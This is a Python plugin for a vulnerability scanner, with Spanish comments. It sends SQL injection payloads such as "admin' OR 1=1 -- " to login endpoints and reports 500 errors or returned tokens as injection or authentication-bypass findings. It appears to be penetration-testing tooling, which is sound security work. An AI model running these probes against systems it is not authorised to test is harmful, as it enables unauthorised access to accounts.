import requests
from core.base_plugin import BasePlugin
from colorama import Fore, Style

class SQLInjectionPlugin(BasePlugin):
    def __init__(self):
        super().__init__(
            name="SQL Injection Scanner (Black Box Edition)",
            description="Detecta SQLi mediante análisis de respuestas 500 y bypass lógico",
            risk_level="Critical"
        )

    def run(self, url, headers=None):
        findings = []
        # Payloads de caja negra: ruptura de sintaxis y bypass lógico
        payloads = ["'", "'))", "admin' OR 1=1 -- ", "admin' #"]
        
        print(f"    {Fore.MAGENTA}[DEBUG SQL]{Style.RESET_ALL} Iniciando ataque de caja negra sobre: {url}")

        if "login" in url.lower():
            print(f"    {Fore.CYAN}[DEBUG SQL]{Style.RESET_ALL} Modo POST JSON activo...")
            for payload in payloads:
                try:
                    # Enviamos el payload en el campo username
                    response = requests.post(url, json={"username": payload, "password": "123"}, timeout=3)
                    
                    # LÓGICA DE CAJA NEGRA:
                    # 1. Si el servidor devuelve 500, es que hemos roto la consulta SQL (Error-based)
                    if response.status_code == 500:
                        findings.append({
                            "msg": f"¡SQLi Crítica Detectada! El servidor colapsó (Status 500) con payload: {payload}",
                            "url": url,
                            "status": 500
                        })
                    
                    # 2. Si el servidor devuelve 200 y un token/authkey, hemos saltado el login (Bypass)
                    elif response.status_code == 200 and ("token" in response.text or "authkey" in response.text):
                        findings.append({
                            "msg": f"¡BYPASS DE AUTENTICACIÓN EXITOSO! Acceso concedido con payload: {payload}",
                            "url": url,
                            "status": 200
                        })
                except:
                    continue
        return findings